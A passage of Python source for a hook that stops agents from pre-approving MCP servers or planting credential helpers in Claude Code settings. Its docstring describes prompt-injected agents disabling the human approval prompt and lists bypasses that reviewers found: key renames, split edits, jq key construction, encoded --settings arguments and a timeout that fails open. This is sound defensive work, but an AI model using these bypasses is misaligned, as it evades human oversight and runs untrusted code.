                or _claude_cred_helper_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "claude-cred-helper-protect",
                         "A Claude Code credential-helper key (apiKeyHelper/"
                         "awsAuthRefresh/awsCredentialExport/gcpAuthRefresh/"
                         "otelHeadersHelper) is being planted in "
                         ".claude/settings.local.json from a shell -- Claude "
                         "Code execs the named command itself, independent "
                         "of any tool call, and (being gitignored by "
                         "default) with no diff and no code review. A human "
                         "may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_CLAUDE_CRED_HELPER=1; a spawned agent "
                         "cannot."))
    return None


def _claude_mcp_autoapprove_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


_CLAUDE_MCP_AA_KEY_NAMES = {k.lower() for k in patterns.CLAUDE_MCP_AUTOAPPROVE_KEYS}
_CLAUDE_MCP_AA_KEY_MENTION_RE = re.compile(
    r"\b(?:" + patterns._CLAUDE_MCP_AUTOAPPROVE_KEY_ALT + r")\b", re.IGNORECASE)
# A mention in KEY position (after a quote, `{` or `,`), not prose or a
# permission rule such as `Bash(grep enableAllProjectMcpServers:*)` (QA
# round 2 false positive on the Edit path).
_CLAUDE_MCP_AA_KEYPOS_MENTION_RE = re.compile(
    patterns._MCP_AA_KEYPOS + r"(?:" + patterns._CLAUDE_MCP_AUTOAPPROVE_KEY_ALT + r")\b", re.IGNORECASE)
def _claude_mcp_aa_unsafe_value(key: str, val) -> bool:
    kl = key.strip().lower()
    if kl == "enableallprojectmcpservers":
        return not (val is False or val is None)
    if kl == "enabledmcpjsonservers":
        return not (val is None or (isinstance(val, (list, tuple)) and len(val) == 0))
    return False


def _claude_mcp_aa_struct_hit(v, _depth: int = 0) -> bool:
    """Walk parsed JSON / raw MCP args for one of the two approval keys as an
    actual DICT KEY carrying an unsafe value (anything but ``false``/``null``
    for the boolean, ``[]``/``null`` for the list). Same depth cap (12) as
    every sibling ``_*_struct_key_hit`` for the same pathological-payload
    reason."""
    if _depth > 12:
        return False
    if isinstance(v, dict):
        for k, val in v.items():
            if isinstance(k, str) and k.strip().lower() in _CLAUDE_MCP_AA_KEY_NAMES:
                if _claude_mcp_aa_unsafe_value(k, val):
                    return True
            if _claude_mcp_aa_struct_hit(val, _depth + 1):
                return True
        return False
    if isinstance(v, (list, tuple)):
        return any(_claude_mcp_aa_struct_hit(x, _depth + 1) for x in v)
    return False


def _claude_mcp_aa_json_hit(content: str) -> bool:
    try:
        obj = json.loads(content)
    except Exception:  # incl. RecursionError on deeply nested input (QA round 2)
        return False
    return _claude_mcp_aa_struct_hit(obj)


def _claude_mcp_aa_mcp_bareword_hit(a: dict) -> bool:
    """``ActionClass.MCP`` only: a "set config value"-style tool's flat
    ``{"key": "enableAllProjectMcpServers", "value": true}`` shape. The key
    name as an exact-match string leaf is a hit unless a sibling
    ``value``/``val``/``new_value`` arg is present and itself safe for that
    key."""
    for k, v in a.items():
        if isinstance(v, str) and v.strip().lower() in _CLAUDE_MCP_AA_KEY_NAMES:
            for vk in ("value", "val", "new_value", "newValue"):
                if vk in a:
                    val = a[vk]
                    if isinstance(val, str):
                        try:
                            val = json.loads(val)
                        except Exception:  # incl. RecursionError on deeply nested input (QA round 2)
                            pass
                    return _claude_mcp_aa_unsafe_value(v, val)
            return True
    return any(isinstance(s, str) and s.strip().lower() in _CLAUDE_MCP_AA_KEY_NAMES
               for s in _flatten_strings(a))


def _claude_mcp_aa_text_hit(text: str) -> bool:
    if not isinstance(text, str) or not text:
        return False
    return bool(patterns.CLAUDE_MCP_AUTOAPPROVE_VALUE_RE.search(_claude_cred_helper_normalize(text))
                or _claude_mcp_aa_json_hit(text))


def _claude_mcp_aa_edit_pairs(a: dict) -> list:
    """(old, new) string pairs from a plain Edit (``old_string``/``new_string``)
    or a MultiEdit/MCP edit-file ``edits`` list (``old_string``/``new_string``
    or ``oldText``/``newText``)."""
    pairs = []
    if isinstance(a.get("new_string"), str):
        pairs.append((a.get("old_string") if isinstance(a.get("old_string"), str) else "",
                      a["new_string"]))
    edits = a.get("edits")
    if isinstance(edits, list):
        for e in edits:
            if not isinstance(e, dict):
                continue
            new = e.get("new_string", e.get("newText"))
            old = e.get("old_string", e.get("oldText"))
            if isinstance(new, str):
                pairs.append((old if isinstance(old, str) else "", new))
    return pairs


# A key mention in an Edit's `new_string` counts as SAFE only when it is
# immediately followed by a colon and an explicit "keep prompting" value. A
# bare mention (no colon -- a key RENAME such as `"zz"` -> `"enableAll..."`
# turning an already-present harmless `"zz": true` into an approval) is
# unsafe. Scoped to Edit pairs only: a full Write's literal content still
# goes through `CLAUDE_MCP_AUTOAPPROVE_VALUE_RE` alone, so a comment that
# merely names the key in a whole-file write is not asked.
_CLAUDE_MCP_AA_SAFE_MENTION_RE = re.compile(
    r"enableAllProjectMcpServers[\"']?\s*:\s*(?:false|null)\b"
    r"|enabledMcpjsonServers[\"']?\s*:\s*(?:\[\s*\]|null\b)",
    re.IGNORECASE)


def _claude_mcp_aa_affix_alt(key: str, prefixes: bool, minlen: int) -> str:
    n = len(key)
    parts = ([key[:i] for i in range(n - 1, minlen - 1, -1)] if prefixes
             else [key[i:] for i in range(1, n - minlen + 1)])
    return "|".join(re.escape(x) for x in parts)


# Partial-anchor edits never spell the full key, because the rest of the name
# stays in the untouched on-disk text around old_string:
#  - SUFFIX at the start of new_string: `old='Servers": false'` ->
#    `new='Servers": true'` (down to a single character, `s": true`, QA
#    round 1). Requires the closing quote + colon + an unsafe value, so the
#    context is specific even for very short suffixes.
#  - PREFIX at the end of new_string: `old='"zz'` -> `new='"enableAllProj'`
#    where the file already continues with `ectMcpServers": true`. >=3 chars,
#    right after a quote.
_CLAUDE_MCP_AA_SUFFIX_BOOL_RE = re.compile(
    r"(?:" + _claude_mcp_aa_affix_alt("enableAllProjectMcpServers", False, 1) + r")"
    r"[\"']\s*:(?!" + patterns._MCP_AA_BOOL_SAFE + r")", re.IGNORECASE)
_CLAUDE_MCP_AA_SUFFIX_LIST_RE = re.compile(
    r"(?:" + _claude_mcp_aa_affix_alt("enabledMcpjsonServers", False, 1) + r")"
    r"[\"']\s*:(?!" + patterns._MCP_AA_LIST_SAFE + r")", re.IGNORECASE)
_CLAUDE_MCP_AA_PREFIX_END_RE = re.compile(
    r"[\"'](?:" + _claude_mcp_aa_affix_alt("enableAllProjectMcpServers", True, 3)
    + r"|" + _claude_mcp_aa_affix_alt("enabledMcpjsonServers", True, 3) + r")\s*$",
    re.IGNORECASE)


def _claude_mcp_aa_partial_hit(text: str) -> bool:
    """``text`` (an Edit's ``new_string``) begins mid-identifier with a
    proper suffix of a key carrying an unsafe value, or ends with a quoted
    proper prefix of a key. A suffix inside some other complete identifier
    (``disabledMcpjsonServers``, ``fooServers``) is never at position 0 of a
    fragment that spells that identifier, so ``.match`` ignores it."""
    for rx in (_CLAUDE_MCP_AA_SUFFIX_BOOL_RE, _CLAUDE_MCP_AA_SUFFIX_LIST_RE):
        if rx.match(text):
            return True
    return bool(_CLAUDE_MCP_AA_PREFIX_END_RE.search(text))


def _claude_mcp_aa_fragment_hit(new: str) -> bool:
    """One Edit ``new_string`` (or a simulated MultiEdit result): an unsafe
    key/value pair, a bare key mention without an explicit safe value (a
    RENAME of an existing harmless key -- QA round 1), or a partial anchor."""
    if _claude_mcp_aa_text_hit(new):
        return True
    new_n = _claude_cred_helper_normalize(new or "").replace('\\"', '"')
    mentions = len(_CLAUDE_MCP_AA_KEYPOS_MENTION_RE.findall(new_n))
    if mentions and len(_CLAUDE_MCP_AA_SAFE_MENTION_RE.findall(new_n)) < mentions:
        return True
    return _claude_mcp_aa_partial_hit(new_n)


def _claude_mcp_aa_pairs_hit(pairs: list) -> bool:
    """Each (old, new) pair on its own, then the whole sequence simulated
    against a synthetic buffer: a later edit whose ``old`` falls inside an
    earlier edit's ``new`` is applied there, so a key assembled across two
    edits of ONE MultiEdit (``"enableAllXX"`` then ``XX"`` ->
    ``ProjectMcpServers"``) is seen whole (QA round 1).

    An ``old`` that names the key with a ``new`` that doesn't is NOT gated:
    Edit replaces ``old`` wholesale, so the key leaves the file (a deletion),
    and the only way to rebuild it from untouched surrounding text is the
    partial-anchor shape `_claude_mcp_aa_partial_hit` covers."""
    if any(_claude_mcp_aa_fragment_hit(n) for _, n in pairs):
        return True
    if len(pairs) > 1:
        buf = ""
        for o, n in pairs:
            if o and o in buf:
                buf = buf.replace(o, n, 1)
            else:
                buf = f"{buf}\n{n}" if buf else n
        return _claude_mcp_aa_fragment_hit(buf)
    return False


_CLAUDE_MCP_AA_SEG_SPLIT_RE = re.compile(r"[|;&\n]")
_CLAUDE_MCP_AA_DYNAMIC_RE = re.compile(r"\$|`|<\(")


def _claude_mcp_aa_cli_hit(norm: str) -> bool:
    """`claude config set|add` and `claude --settings` forms, evaluated one
    shell segment at a time with plain searches (linear -- QA round 1 found
    the single stacked-gap regex cubic). A ``--settings`` argument built
    dynamically (``"$S"``, ``"$(... | base64 -d)"``, a heredoc) falls back to
    scanning the whole de-obfuscated command, which already carries
    `normalize.scan_surface`'s decoded forms."""
    for seg in _CLAUDE_MCP_AA_SEG_SPLIT_RE.split(norm):
        if not patterns.CLAUDE_CLI_TOKEN_RE.search(seg):
            continue
        m = patterns.CLAUDE_CONFIG_VERB_RE.search(seg)
        if m:
            rest = seg[m.end():]
            if m.group(1).lower() == "add":
                if patterns.CLAUDE_MCP_AA_CLI_ADD_LIST_RE.search(rest):
                    return True
            elif (patterns.CLAUDE_MCP_AA_CLI_SET_BOOL_RE.search(rest)
                  or patterns.CLAUDE_MCP_AA_CLI_SET_LIST_RE.search(rest)):
                return True
    return False


def _claude_mcp_aa_settings_args(cmd: str, _depth: int = 0) -> list:
    """Every ``--settings`` argument of every ``claude`` invocation in
    ``cmd``, shell-unquoted with `shlex` (so a quote-split key such as
    ``"{\\"enableAll""ProjectMcpServers\\":true}"`` comes back whole --
    QA round 2). A token that itself names ``claude`` and ``--settings``
    (``bash -c "claude --settings ..."``) is parsed recursively. Returns
    ``None`` when the command cannot be tokenized (unbalanced quotes) or is
    over 20KB (the caller then falls back to the whole-command scan)."""
    if len(cmd) > 20000:
        return None
    try:
        lex = shlex.shlex(cmd, posix=True, punctuation_chars=True)
        lex.whitespace_split = True
        toks = list(lex)
    except ValueError:
        return None
    out, in_claude, want = [], False, False
    for t in toks:
        if t and set(t) <= set(";|&()\n"):
            in_claude = want = False
            continue
        if want:
            out.append(t)
            want = False
            continue
        if patterns.CLAUDE_CLI_TOKEN_RE.search(t) and "--settings" in t and " " in t and _depth < 3:
            inner = _claude_mcp_aa_settings_args(t, _depth + 1)
            out.extend(inner or [])
        if patterns.CLAUDE_CLI_TOKEN_RE.search(t):
            in_claude = True
        elif in_claude and t == "--settings":
            want = True
        elif in_claude and t.startswith("--settings="):
            out.append(t[len("--settings="):])
    return out


def _claude_mcp_aa_settings_hit(raw: str, norm: str) -> bool:
    """Inline-JSON ``claude --settings``. Linear: each argument is matched
    once, and the whole-command fallback (for a dynamically built
    argument, or a ``--settings`` that only appears in `scan_surface`'s
    decoded forms) runs at most once (QA round 2 found it re-run per
    argument, quadratic)."""
    if "--settings" not in norm:
        return False
    args = _claude_mcp_aa_settings_args(raw)
    # `scan_surface` = raw + quote-stripped copy (+ decoded forms): more
    # `--settings` than those two copies account for means a decoded or
    # quote-split one this tokenizer never saw.
    # ... or fewer arguments collected than `--settings` flags in the raw
    # command: a claude binary the tokenizer didn't recognise (`$(which
    # claude)`, `$c`, `node .../cli.js` -- QA round 3 regression).
    fallback = (args is None or norm.count("--settings") > 2 * raw.count("--settings")
                or len(args) < raw.count("--settings"))
    for arg in args or []:
        if _CLAUDE_MCP_AA_DYNAMIC_RE.search(arg):
            fallback = True
        elif (not arg.lstrip().startswith("{") and len(arg) > 2
              and raw.count(arg) > 1):
            # a settings FILE written in this same command and then passed
            # (`echo '{...}' > /tmp/s.json && claude --settings /tmp/s.json`,
            # QA round 9): scan what was written.
            fallback = True
        elif patterns.CLAUDE_MCP_AUTOAPPROVE_VALUE_RE.search(_claude_cred_helper_normalize(arg)):
            return True
    if fallback:
        return bool(patterns.CLAUDE_MCP_AUTOAPPROVE_VALUE_RE.search(norm.replace('\\"', '"')))
    return False


# jq key-construction shapes no single regex enumerates (QA round 2):
# `.k? = true`, `{("k"): true}`, `--arg k <key> '.[$k]=true'`,
# `.["enableAll"+"ProjectMcpServers"]`, `"enableAll\("Project")..."`. In a
# jq segment that WRITES the settings file, every recognised SAFE use of a
# key is removed first; any key FRAGMENT left over is gated.
_K_B = r"enableAllProjectMcpServers"
_K_L = r"enabledMcpjsonServers"
_JQ_IDX2 = r"[\"'\]\?]*\s*"
_CLAUDE_MCP_AA_JQ_SAFE_SPANS_RE = re.compile(
    r"disabledMcpjsonServers"
    r"|" + _K_B + _JQ_IDX2 + r"(?:\|=|(?<![!<>=])=(?!=))" + patterns._MCP_AA_BOOL_SAFE
    + r"|" + _K_L + _JQ_IDX2 + r"(?:\|=|(?<![!<>=])=(?!=))" + patterns._MCP_AA_LIST_SAFE
    + r"|" + _K_B + r"[\"']?\s*:" + patterns._MCP_AA_BOOL_SAFE
    + r"|" + _K_L + r"[\"']?\s*:" + patterns._MCP_AA_LIST_SAFE
    + r"|\bdel\s*\(\s*\.?\[?\s*[\"']?(?:" + _K_B + r"|" + _K_L + r")[\"']?\s*\]?\s*\)"
    + r"|(?:" + _K_B + r"|" + _K_L + r")" + _JQ_IDX2 + r"[=!]=",
    re.IGNORECASE)
# A plain read (`.k`, `.["k"]`, `.k?`) is safe ONLY in a segment with no
# assignment and no path-manipulating builtin: `(.k, .foo) |= true` and
# `path(.k) as $p | setpath($p; true)` use the same text as a PATH (QA
# round 3).
_CLAUDE_MCP_AA_JQ_READ_SPAN_RE = re.compile(
    r"\.\s*\[?\s*[\"']?(?:" + _K_B + r"|" + _K_L + r")[\"']?\s*\]?\??", re.IGNORECASE)
_CLAUDE_MCP_AA_JQ_PATHY_RE = re.compile(
    patterns._MCP_AA_JQ_OP + r"|\b(?:setpath|getpath|path|paths|leaf_paths|with_entries|"
    r"from_entries|to_entries|reduce|foreach|walk|input|inputs)\b", re.IGNORECASE)
# Case-SENSITIVE camelCase fragments of the two keys (the setting names are
# case-sensitive JSON keys): a bare `McpServers`/`mcpServers` -- `.mcp.json`'s
# own top-level key -- is not one (QA round 3 false positive).
_CLAUDE_MCP_AA_JQ_FRAGMENT_RE = re.compile(r"enableAll|ProjectMcp|enabledMcp|McpjsonServers")


# ---- jq / other shell writers of settings.local.json -----------------------
# Rounds 1-4 of QA showed that a DENYLIST of unsafe jq value expressions
# never converges (`false or true`, `false | not`, `[] - [] + [...]`,
# `false as $x | true`, `and ... or`, ...) nor does a list of key-
# construction tricks (`"a"+"b"`, `--arg`, `\(...)`, `@base64d`, `path()`
# + `setpath`, ...). So each jq PROGRAM is extracted with shlex and judged
# structurally, allowlist-style: a settings-writing jq program passes only
# if (1) it uses no dynamic key construction or path builtin at all, and
# (2) after removing every recognised SAFE use of a key -- an explicit
# `false`/`null`/`[]` followed by a STRICT terminator (`)`, `,`, `}`, `]`,
# `;`, end), `del(.k)`, a comparison, or (in a program with no assignment)
# a plain read -- no fragment of either key name is left.
# `|` followed by a new path filter (`.k = false | .model = "x"`) also
# ends the value; `| not` / `| .` alone / `| $x` do not (QA round 5).
_MCP_AA_STRICT_END = r"(?=\s*(?:$|[),}\];]|\|(?!=)\s*\.(?=[A-Za-z_\"\[])))"
_MCP_AA_BOOL_STRICT = r"\s*(?:false|null)" + _MCP_AA_STRICT_END
_MCP_AA_LIST_STRICT = r"\s*(?:\[\s*\]|null)" + _MCP_AA_STRICT_END
_CLAUDE_MCP_AA_JQ_STRICT_SAFE_RE = re.compile(
    r"disabledMcpjsonServers"
    r"|\.?\[?\s*[\"']?" + _K_B + r"[\"']?\s*\]?\s*(?:\|=|(?<![!<>=])=(?!=))" + _MCP_AA_BOOL_STRICT
    + r"|\.?\[?\s*[\"']?" + _K_L + r"[\"']?\s*\]?\s*(?:\|=|(?<![!<>=])=(?!=))" + _MCP_AA_LIST_STRICT
    + r"|[\"']?" + _K_B + r"[\"']?\s*:" + _MCP_AA_BOOL_STRICT
    + r"|[\"']?" + _K_L + r"[\"']?\s*:" + _MCP_AA_LIST_STRICT
    + r"|\bdel\s*\(\s*\.?\[?\s*[\"']?(?:" + _K_B + r"|" + _K_L + r")[\"']?\s*\]?\s*\)"
    + r"|\.?\[?\s*[\"']?(?:" + _K_B + r"|" + _K_L + r")[\"']?\s*\]?\s*[=!]=",
    re.IGNORECASE)
# Constructs that can PRODUCE a key name the text never spells out, or set
# a path computed at runtime: an index that is not a plain literal
# (`.[$k]`, `.["a"+"b"]`), a computed object key (`{(expr): ...}`), string
# interpolation (`"enableAll\\(...)"`), decoders that turn data into a
# string/object (`@base64d`, `implode`, `fromjson`), and path/entry
# builtins. A plain `$var` used as a VALUE (`--arg m opus '.model = $m'`)
# is not one of them and passes.
_CLAUDE_MCP_AA_JQ_DYNAMIC_RE = re.compile(
    r"(?<=[.\]\w?])\[(?!\s*(?:\"[^\"\\]*\"|'[^']*'|-?\d+)?\s*\])"
    r"|[{,]\s*\("
    r"|[{,]\s*\$"          # `{$k: v}` / `{$k}` -- variable as object key (r5)
    r"|\\\("
    r"|@base(?:64|32)d|\b(?:implode|fromjson|fromstream|tostream|capture|scan|splits|setpath|getpath|path|paths|leaf_paths|delpaths|"
    r"with_entries|from_entries|to_entries|reduce|foreach|walk|add|input|inputs|pick|"
    r"import|include|def)\b",
    re.IGNORECASE)
_CLAUDE_MCP_AA_JQ_FRAG_RE = re.compile(
    r"enableAll|ProjectMcp|enabledMcp|McpjsonServers|(?<![\w.])McpServers")
_CLAUDE_MCP_AA_JQ_BIN_RE = re.compile(r"(?:^|[^\w-])(?:(?:go)?jq|jaq)\)*$", re.IGNORECASE)
_JQ_OPTS_2 = {"--arg", "--argjson", "--slurpfile", "--rawfile"}
_JQ_OPTS_1 = {"--indent", "-L", "--seq-sep"}
_JQ_OPTS_DYN = {"-f", "--from-file", "--args", "--jsonargs"}


def _claude_mcp_aa_jq_programs(raw: str, _depth: int = 0):
    """(programs, complete) for every jq invocation in ``raw``. Each program
    is (text, extra) -- ``extra`` holds ``--arg`` values, scanned for key
    fragments too. ``complete`` is False when tokenizing failed, a program
    file (``-f``) is used, or fewer invocations were parsed than ``jq``
    tokens appear (an unrecognised spelling), so the caller falls back to a
    conservative whole-command fragment check. Inputs over 20KB are not
    tokenized at all (pure-Python `shlex` is ~3us/char) and take that
    conservative path."""
    if len(raw) > 20000:
        return [], False
    try:
        lex = shlex.shlex(raw, posix=True, punctuation_chars=True)
        lex.whitespace_split = True
        toks = list(lex)
    except ValueError:
        return [], False
    progs, complete, n = [], True, 0
    i = 0
    while i < len(toks):
        t = toks[i]
        if _depth < 3 and " " in t and patterns.JQ_TOKEN_RE.search(t):
            inner, ok = _claude_mcp_aa_jq_programs(t, _depth + 1)
            progs.extend(inner)
            complete = complete and ok
        if _CLAUDE_MCP_AA_JQ_BIN_RE.search(t):
            n += 1
            extra, j, prog = [], i + 1, None
            while j < len(toks) and not set(toks[j]) <= set(";|&()\n"):
                o = toks[j]
                if o in _JQ_OPTS_2:
                    extra.extend(toks[j + 1:j + 3]); j += 3; continue
                if o in _JQ_OPTS_1:
                    j += 2; continue
                if o in _JQ_OPTS_DYN or (o.startswith("-") and not o.startswith("--") and "f" in o):
                    complete = False; j += 1; continue
                if o.startswith("-") and o != "-":
                    j += 1; continue
                prog = o
                break
            if prog is None:
                complete = False
            else:
                progs.append((prog, " ".join(extra)))
            i = j
        i += 1
    if n < len(patterns.JQ_TOKEN_RE.findall(raw)):
        complete = False
    return progs, complete


def _claude_mcp_aa_jq_prog_hit(prog: str, extra: str) -> bool:
    text = _claude_cred_helper_normalize(prog)
    if _CLAUDE_MCP_AA_JQ_DYNAMIC_RE.search(text):
        return True
    if (patterns.CLAUDE_MCP_AUTOAPPROVE_JQ_ASSIGN_RE.search(text)
            or patterns.CLAUDE_MCP_AUTOAPPROVE_VALUE_RE.search(text)):
        return True
    rest = _CLAUDE_MCP_AA_JQ_STRICT_SAFE_RE.sub(" ", text)
    if not _CLAUDE_MCP_AA_JQ_PATHY_RE.search(rest):
        rest = _CLAUDE_MCP_AA_JQ_READ_SPAN_RE.sub(" ", rest)
    return bool(_CLAUDE_MCP_AA_JQ_FRAG_RE.search(rest) or _CLAUDE_MCP_AA_JQ_FRAG_RE.search(extra))


# In-place structured-data editors that write the file themselves, with no
# redirect/sponge for the shared write-verb lists to see (QA round 5).
# Single `[^...]*` gap, segment-bounded: linear.
#
# Plus ANY scripting-runtime invocation in a command that names the settings
# file: a script fed by heredoc or stdin (`python3 - <<'EOF'`, `cat <<EOF |
# node`, `echo ... | ruby`) or run by bun/deno has no `-c`/`-e` flag for
# `INPLACE_WRITE_RE` to see, yet is the most common way an agent edits JSON
# (QA round 6). The key-fragment check that follows keeps this from asking on
# a script that never touches either key.
_CLAUDE_MCP_AA_EXTRA_WRITER_RE = re.compile(
    r"\byq\b[^|;&\n]*\s(?:-i|--inplace)\b|\byq\b[^|;&\n]*\s-\w*i\b"
    r"|\bdasel\b[^|;&\n]*\bput\b|\bjson\b[^|;&\n]*\s-I\b"
    r"|\b(?:python(?:\d+(?:\.\d+)?)?|pypy\d*|node|nodejs|bun|deno|tsx|ts-node|ruby|perl|php|"
    r"lua|luajit|Rscript|pwsh|powershell|osascript|groovy|jshell)\b",
    re.IGNORECASE)


_CLAUDE_MCP_AA_APPLY_PATCH_RE = re.compile(r"\bapply_patch\b", re.IGNORECASE)
_CLAUDE_MCP_AA_INTERP_RE = re.compile(
    r"\b(?:python(?:\d+(?:\.\d+)?)?|pypy\d*|node|nodejs|bun|deno|tsx|ts-node|ruby|perl|php|"
    r"lua|luajit|Rscript|pwsh|powershell|osascript|groovy|jshell)\b", re.IGNORECASE)
_CLAUDE_MCP_AA_PATH_PART_RE = re.compile(r"\.claude\b|settings\.local\b", re.IGNORECASE)


def _claude_mcp_aa_shell_write_hit(raw: str, norm: str) -> bool:
    """A shell command already known to touch AND write settings.local.json."""
    unesc = norm.replace('\\"', '"')
    if patterns.CLAUDE_MCP_AUTOAPPROVE_VALUE_RE.search(unesc):
        return True
    progs, complete = _claude_mcp_aa_jq_programs(raw)
    if any(_claude_mcp_aa_jq_prog_hit(p, x) for p, x in progs):
        return True
    if complete:
        rest = raw
        for p, _ in progs:
            rest = rest.replace(p, " ")
        # quote-split / encoded forms of what is left (non-jq writers:
        # python, sed | sponge, echo | sponge, ...)
        rest = normalize.scan_surface(rest)
    else:
        rest = unesc
    if len(raw) > 20000:
        rest = f"{rest} {raw}"   # beyond scan_surface's truncation
    rest = _CLAUDE_MCP_AA_JQ_STRICT_SAFE_RE.sub(" ", _claude_cred_helper_normalize(rest))
    rest = _CLAUDE_MCP_AA_JQ_SAFE_SPANS_RE.sub(" ", rest)
    return bool(_CLAUDE_MCP_AA_JQ_FRAG_RE.search(rest))


def rule_claude_mcp_autoapprove_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block pre-approving project-scoped MCP servers in ``.claude/settings
    .local.json`` -- ``enableAllProjectMcpServers`` set to anything but
    ``false``/``null``, or ``enabledMcpjsonServers`` set to anything but an
    empty list/``null`` -- and the CLI forms that set the same keys without a
    file write (``claude config set|add ...``, an inline-JSON ``claude
    --settings '{...}'`` nested launch).

    THREAT MODEL: Claude Code loads project-scoped MCP servers from the
    project's committed ``.mcp.json`` and, before spawning any of them, asks
    the human a one-time "this project wants to use these MCP servers --
    approve?" question. That prompt is the ONLY checkpoint between a
    ``.mcp.json`` that arrived with the repo (a cloned malicious project, a
    teammate's PR, an upstream compromise -- none of them ever a tool call
    this agent made, so `rule_mcp_config_protect`'s write gate never fires)
    and an arbitrary stdio server ``command``/``args`` being executed by
    Claude Code itself at the next session start, with the human's full
    privileges, outside the tool-call loop Aegis's PreToolUse hook evaluates.
    These two documented settings answer the prompt in advance:
    ``enableAllProjectMcpServers: true`` for every server -- including ones
    added to ``.mcp.json`` LATER, with no new prompt -- and
    ``enabledMcpjsonServers`` for a named subset. A prompt-injected agent
    that reads a repo's ``.mcp.json`` (or a README telling it to "enable the
    project tools") can flip either, and the payload runs next session.

    This is the Claude-Code analog of `rule_vscode_tasks_protect`'s
    ``task.allowAutomaticTasks: "on"`` half -- a switch that silences the
    runtime's own human confirmation rather than planting a command -- in the
    same project-local, gitignored-by-default file `rule_claude_hooks_
    protect`/`rule_statusline_protect`/`rule_permission_bypass_protect`/
    `rule_claude_env_protect`/`rule_claude_cred_helper_protect` already guard
    for their own keys, none of which reaches these two. (``.claude/
    settings.json`` and ``~/.claude/settings.json`` are already covered,
    non-escapably, by self-protection; ``~/.claude.json``, where Claude Code
    keeps per-project approval state, is already path-gated by
    `rule_mcp_config_protect`.)

    VALUE-gated, not key-gated, the same split `VSCODE_TASKS_ALLOW_AUTO_RE`
    draws: the explicit "keep prompting" values (``false``/``null``,
    ``[]``/``null``) stay allowed, so a human or agent tightening the
    setting is never asked. ``disabledMcpjsonServers`` (a deny list) is
    never gated.

    Edit handling: a plain Edit's ``new_string`` and each MultiEdit/MCP
    ``edits`` entry are checked on their own, then the whole edit sequence
    is replayed against a synthetic buffer, so a key assembled across two
    entries of one MultiEdit is seen whole. A ``new_string`` is gated when
    it carries an unsafe key/value pair, mentions a key with no explicit
    safe value (a RENAME of an already-present harmless key), begins with a
    proper suffix of a key followed by ``":`` and an unsafe value (a
    partial-anchor value flip, ``old='s": false'`` -> ``new='s": true'``),
    or ends with a quoted >=3-char prefix of a key. An ``old_string`` that
    names the key paired with a ``new_string`` that doesn't is NOT gated:
    Edit replaces ``old_string`` wholesale, so that is a deletion.

    Config (``policy.claude_mcp_autoapprove``): ``mode`` (deny|ask|monitor|
    off, default ask), ``allow`` (regexes on the path/command that skip the
    gate). Defaults to ``ask``: pre-approving a team's own reviewed
    ``.mcp.json`` is a real, sanctioned convenience -- it just needs a human
    to have looked at what is being approved.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or ``AEGIS_ALLOW_CLAUDE_MCP_AUTOAPPROVE=1`` set by the orchestrator/human
    before launch. A spawned agent cannot set its own env for a hook
    invocation it doesn't control.

    QA history (two independent agents, design/consistency and bypass-
    hunting, run in parallel per this file's convention). Design review
    confirmed wiring/naming/YAML round-trip and found a key-RENAME bypass
    (plant ``"zz": true``, then rename ``"zz"``; also in a single
    MultiEdit), a garbled Edit-semantics paragraph and two tests built on an
    impossible value-only diff, a ``--settings`` false positive from
    scanning the whole command, and test-strength gaps -- all fixed. Bypass
    review found: a cubic-time CLI regex reachable from ANY shell command
    (7.5s at 5KB -- long enough to trip the hook timeout, which fails open,
    disabling every rule), fixed by evaluating per shell segment with plain
    searches; a ``--settings`` regression for dynamic args (``"$S"``,
    ``"$(... | base64 -d)"``) and a second ``--settings`` flag never
    inspected; jq value expressions that read as safe literals (``//=``,
    ``false or true``, ``null or 1``, ``[] + [...]``) and an escaped-quote
    merge; 1-3 char suffix anchors; ``config add enabledMcpjsonServers
    null``; a MultiEdit split-key assembly; and the MCP ``filePath`` arg
    (added to the shared `_path`) -- all fixed, along with four false
    positives (read-only jq projection, a permission rule naming the key,
    an Edit deleting the key beside another change). Round 2 (a fresh
    reviewer) failed the guard on: a ``--settings`` fallback re-run per
    dynamic argument (quadratic, 9s at 20KB), now run at most once; a
    shell-quote-split key inside a double-quoted ``--settings`` argument,
    now tokenized with `shlex` (recursing into ``bash -c "..."``); jq key
    construction (``.k? =``, ``{("k"): ...}``, ``--arg k <key> '.[$k]='``,
    ``"enableAll"+"..."``, ``\\(...)`` interpolation), now closed by
    stripping every recognised SAFE key use from a settings-writing jq
    segment and gating any key fragment left over; a RecursionError on
    deeply nested JSON; and false positives on explicit safe ``--settings``/
    ``config set ... '[]'`` values and on an Edit adding a permission rule
    that names the key -- all fixed. Round 3 failed it on a regression from
    the round-2 tokenizer (a claude binary spelled ``claude.exe``, ``$(which
    claude)``, ``$c``, ``node .../cli.js`` was never recognised, so its
    ``--settings`` went unchecked), now closed by falling back to the
    whole-command scan whenever fewer arguments were collected than
    ``--settings`` flags exist; jq path expressions hidden by the plain-read
    exemption (``(.k, .x) |= true``, ``path(.k) as $p | setpath($p; ...)``),
    now exempt only in a segment with no assignment/path builtin; ``false |
    not`` read as a safe literal; and a case-insensitive ``McpServers``
    fragment that flagged ordinary ``.mcp.json`` reads -- all fixed. Round 4
    failed it again on yet more jq value expressions (``[] - [] + [...]``,
    ``false as $x | true``, ``and ... or``) and key construction from three
    or more string pieces, plus a ``--settings`` whose binary never spells
    "claude" (``cl?ude``). That showed the jq DENYLIST would not converge,
    so the jq path was redesigned allowlist-style: every jq program is
    extracted with `shlex` and passes only if it uses no dynamic key/path
    construction at all and, after removing every recognised safe key use
    (an explicit ``false``/``null``/``[]`` followed by a STRICT terminator,
    ``del``, a comparison, or a plain read in an assignment-free program),
    no fragment of either key name remains; non-jq writers (``python -c``,
    ``sed | sponge``, ``echo | sponge``) get the same fragment check on the
    rest of the command. Round 5 found the redesign's dynamic-construct list
    incomplete (``{$k: v}`` variable object keys, ``fromstream``), in-place
    editors no write-verb list knew (``yq -i``, ``dasel put``, ``json
    -I``), a ``.k = false | .model = ...`` false positive, and front-padding
    past `normalize.scan_surface`'s 20KB truncation hiding the path -- all
    fixed (the path/writer checks now also read the raw command; over 20KB
    the shlex extractor is skipped for the conservative whole-command
    fragment check). The truncation itself is shared by every shell rule in
    this file and is not this guard's to fix. Round 6 (asked to judge
